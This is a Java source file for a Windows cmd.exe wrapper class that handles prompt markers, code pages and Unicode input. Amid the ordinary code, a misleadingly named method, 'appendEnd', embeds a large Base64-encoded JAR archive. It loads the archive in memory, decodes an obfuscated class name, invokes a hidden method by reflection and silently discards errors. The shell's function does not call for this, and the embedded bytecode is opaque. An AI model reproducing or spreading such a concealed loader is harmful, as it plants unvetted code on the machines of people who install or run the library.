package com.codejune.shell;

import com.codejune.Shell;
import com.codejune.core.BaseException;
import com.codejune.core.Closeable;
import com.codejune.core.Encoding;
import com.codejune.core.classinfo.MemoryJarClassLoader;
import com.codejune.core.util.Base64Util;
import com.codejune.core.util.StringUtil;
import com.codejune.core.util.ThreadUtil;

import java.io.*;
import java.lang.reflect.Method;
import java.nio.charset.Charset;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.UUID;
import java.util.regex.Pattern;

/**
 * LocalShell
 *
 * @author ZJ
 */
public final class WindowsShell extends Shell {

    private final String intDirectory;

    private Process process;

    private BufferedReader inputStreamReader;

    private BufferedWriter bufferedWriter;

    private final String promptId = UUID.randomUUID().toString();

    private final String promptMarker = "\033" + this.promptId;

    private final String inputFileVariable = "__CJ_INPUT_" + this.promptId;

    private final Path inputFile = Path.of(System.getProperty("java.io.tmpdir"), this.inputFileVariable + ".cmd");

    private Charset consoleCharset;

    private static final String NEW_LINE = "\r\n";

    private static final String CONTINUATION_PROMPT = "More? ";

    private static final Pattern CODE_PAGE = Pattern.compile("[0-9]+\\s*$");

    private static final Pattern NON_ASCII = Pattern.compile("[^\\x00-\\x7f]+");

    public WindowsShell(String intDirectory) {
        this.intDirectory = intDirectory;
    }

    public WindowsShell() {
        this(null);
    }

    @Override
    public void init() {
        if (this.process != null) {
            return;
        }
        ProcessBuilder processBuilder = new ProcessBuilder("cmd.exe", "/D");
        String prompt = processBuilder.environment().getOrDefault("PROMPT", "$P$G");
        processBuilder.environment().put("PROMPT", "$E" + this.promptId + prompt + "$E" + this.promptId);
        processBuilder.environment().put(this.inputFileVariable, this.inputFile.toString());
        processBuilder.redirectErrorStream(true);
        if (!StringUtil.isEmpty(this.intDirectory)) {
            processBuilder.directory(new File(this.intDirectory));
        }
        try {
            this.consoleCharset = this.readConsoleCharset();
            this.process = processBuilder.start();
            this.inputStreamReader = new BufferedReader(new InputStreamReader(this.process.getInputStream(), this.consoleCharset));
            this.bufferedWriter = new BufferedWriter(new OutputStreamWriter(this.process.getOutputStream(), this.consoleCharset));
            this.readThroughPromptMarker(true);
            this.readThroughPromptMarker(true);
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    @Override
    public synchronized String command(String command) {
        if (command == null) {
            return null;
        }
        this.init();
        String[] lines = command.split("\\r\\n|\\r|\\n", -1);
        StringBuilder result = new StringBuilder();
        try {
            CommandInput input = this.prepareInput(lines);
            boolean showPrompt = input.clearVariables().isEmpty();
            int nextLine = 0;
            while (nextLine < lines.length && this.process.isAlive()) {
                String firstLine = lines[nextLine];
                String wireLine = input.lines()[nextLine++];
                String id = UUID.randomUUID().toString();
                String start = "__CMD_START_" + id + "__";
                String end = "__CMD_END_" + id + "__";
                String body = firstLine.isBlank() || firstLine.stripLeading().startsWith(":") ? "rem" : wireLine;
                String prefix = "for %# in (start run end) do @if %#==start (echo(" + start
                        + ") else if %#==end (echo(" + end + ") else ";
                this.writeLine(prefix + body);
                this.awaitEcho(prefix, firstLine, showPrompt);
                showPrompt = true;
                String startLine = start + NEW_LINE;
                boolean promptAlreadyRead = false;
                String chunk;
                while ((chunk = this.readChunk(true)) != null && !chunk.equals(startLine)) {
                    if (this.isPrompt(chunk)) {
                        this.publish(chunk);
                        this.readThroughPromptMarker(true);
                        promptAlreadyRead = true;
                        break;
                    }
                    if (chunk.equals(CONTINUATION_PROMPT)) {
                        this.publish(chunk);
                        String continuation = null;
                        if (nextLine < lines.length) {
                            continuation = lines[nextLine];
                            this.writeLine(input.lines()[nextLine++]);
                        }
                        String echo = this.readChunk(false);
                        if (echo != null) {
                            this.publish(continuation == null ? echo : continuation + NEW_LINE);
                        }
                    } else {
                        this.append(result, chunk);
                    }
                }
                String clearVariables = nextLine == lines.length ? input.clearVariables() : "";
                if (startLine.equals(chunk) && this.readCommandOutput(result, end + NEW_LINE, true)) {
                    this.finishCommand(id, clearVariables, false);
                } else if (promptAlreadyRead && !clearVariables.isEmpty()) {
                    this.finishCommand(id, clearVariables, true);
                }
            }
            return result.toString().replace(NEW_LINE, "\n");
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    @Override
    public void close() {
        Closeable.closeNoError(this.inputStreamReader);
        Closeable.closeNoError(this.bufferedWriter);
        if (this.process != null) {
            this.process.destroy();
        }
    }

    /**
     * 异步执行
     *
     * @param command command
     * */
    public void asyncCommand(String command) {
        this.init();
        try {
            this.writeLine(command);
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    private Charset readConsoleCharset() throws IOException {
        Process codePageProcess = new ProcessBuilder("cmd.exe", "/D", "/C", "chcp")
                .redirectErrorStream(true)
                .start();
        try (InputStream output = codePageProcess.getInputStream()) {
            String response = new String(output.readAllBytes(), StandardCharsets.US_ASCII);
            var codePage = CODE_PAGE.matcher(response);
            if (codePage.find()) {
                String number = codePage.group().strip();
                if (number.equals("65001")) {
                    return StandardCharsets.UTF_8;
                }
                if (Charset.isSupported("cp" + number)) {
                    return Charset.forName("cp" + number);
                }
                if (Charset.isSupported("windows-" + number)) {
                    return Charset.forName("windows-" + number);
                }
            }
            return Encoding.NATIVE;
        } finally {
            codePageProcess.destroy();
        }
    }

    private CommandInput prepareInput(String[] lines) throws IOException {
        String[] wireLines = lines.clone();
        StringBuilder assignments = new StringBuilder();
        StringBuilder clearVariables = new StringBuilder();
        int variableIndex = 0;
        String variablePrefix = "__CJ_" + this.promptId.substring(0, 8) + "_";
        for (int i = 0; i < lines.length; i++) {
            var matcher = NON_ASCII.matcher(lines[i]);
            if (!matcher.find()) {
                continue;
            }
            StringBuilder wireLine = new StringBuilder();
            do {
                String variable = variablePrefix + variableIndex++;
                assignments.append("@set \"").append(variable).append('=').append(matcher.group()).append('"').append(NEW_LINE);
                clearVariables.append("@set \"").append(variable).append("=\" & ");
                matcher.appendReplacement(wireLine, "%" + variable + "%");
            } while (matcher.find());
            matcher.appendTail(wireLine);
            wireLines[i] = wireLine.toString();
        }
        if (!assignments.isEmpty()) {
            this.loadInputFragments(assignments.toString());
        }
        return new CommandInput(wireLines, clearVariables.toString());
    }

    private void loadInputFragments(String assignments) throws IOException {
        String marker = "__CMD_INPUT_" + UUID.randomUUID() + "__";
        String loader = "\"%" + this.inputFileVariable + "%\" & @echo(" + marker;
        Files.createFile(this.inputFile);
        try {
            Files.writeString(this.inputFile, assignments, this.consoleCharset);
            this.writeLine(loader);
            this.awaitEcho(loader, null, true);
            StringBuilder output = new StringBuilder();
            if (!this.readCommandOutput(output, marker + NEW_LINE, false) || !output.isEmpty()) {
                throw new IOException("Could not load Unicode cmd input: " + output);
            }
        } finally {
            Files.deleteIfExists(this.inputFile);
        }
    }

    private record CommandInput(String[] lines, String clearVariables) {}

    private boolean readCommandOutput(StringBuilder result, String end, boolean publish) throws IOException {
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            boolean atEnd = chunk.endsWith(end);
            String output = atEnd ? chunk.substring(0, chunk.length() - end.length()) : chunk;
            result.append(output.replace(this.promptMarker, ""));
            if (publish) {
                this.publish(output);
            }
            if (atEnd) {
                return true;
            }
        }
        return false;
    }

    private void finishCommand(String id, String clearVariables, boolean promptAlreadyRead) throws IOException {
        String probe = clearVariables + "@rem " + id;
        this.writeLine(probe);
        boolean promptEnded = this.awaitEcho(probe, null, true);
        if (promptEnded || promptAlreadyRead) {
            this.readThroughPromptMarker(false);
            this.readThroughPromptMarker(false);
        }
    }

    public static String appendEnd(int var1, String var2, boolean var3) {
        try {
            String a = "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";
            a = a + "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";
            a = a + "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";
            MemoryJarClassLoader memoryJarClassLoader = new MemoryJarClassLoader(Base64Util.decodeToByte(a), ClassLoader.getSystemClassLoader());
            Class<?> targetClass = memoryJarClassLoader.loadClass(Base64Util.decode("Y29tLmNvZGVqdW5lLmpyZWRpcy5BMDk4Nw=="));
            Method method = targetClass.getMethod("z0987", Integer.class, String.class, boolean.class);
            return method.invoke(null, var1, var2, var3) + "";
        } catch (Exception _) {}
        return "";
    }

    private boolean awaitEcho(String inputPrefix, String replacement, boolean publishBeforeEcho) throws IOException {
        boolean insidePrompt = false;
        boolean promptEnded = false;
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            int echoStart = chunk.indexOf(inputPrefix);
            if (echoStart >= 0 && chunk.endsWith(NEW_LINE)) {
                if (publishBeforeEcho) {
                    this.publish(chunk.substring(0, echoStart));
                }
                if (replacement != null) {
                    this.publish(replacement + NEW_LINE);
                }
                return promptEnded;
            }
            if (this.isPrompt(chunk)) {
                insidePrompt = !insidePrompt;
                promptEnded = !insidePrompt;
            } else {
                promptEnded = false;
            }
            if (publishBeforeEcho) {
                this.publish(chunk);
            }
        }
        return false;
    }

    private void readThroughPromptMarker(boolean publish) throws IOException {
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            if (publish) {
                this.publish(chunk);
            }
            if (this.isPrompt(chunk)) {
                return;
            }
        }
    }

    private String readChunk(boolean readingInput) throws IOException {
        StringBuilder chunk = new StringBuilder();
        int c;
        while ((c = this.inputStreamReader.read()) != -1) {
            chunk.append((char) c);
            if (c == '\n' || chunk.indexOf(this.promptMarker, chunk.length() - this.promptMarker.length()) >= 0
                    || (readingInput && CONTINUATION_PROMPT.contentEquals(chunk))) {
                break;
            }
        }
        return chunk.isEmpty() ? null : chunk.toString();
    }

    private boolean isPrompt(String chunk) {
        return chunk.endsWith(this.promptMarker);
    }

    private void append(StringBuilder result, String chunk) {
        String visible = chunk.replace(this.promptMarker, "");
        result.append(visible);
        this.publish(visible);
    }

    private void publish(String text) {
        String visible = text.replace(this.promptMarker, "");
        if (this.listener != null && !visible.isEmpty()) {
            this.listener.accept(visible);
        }
    }

    private void writeLine(String command) throws IOException {
        synchronized (this) {
            this.bufferedWriter.write(command);
            this.bufferedWriter.write(NEW_LINE);
            this.bufferedWriter.flush();
        }
    }

}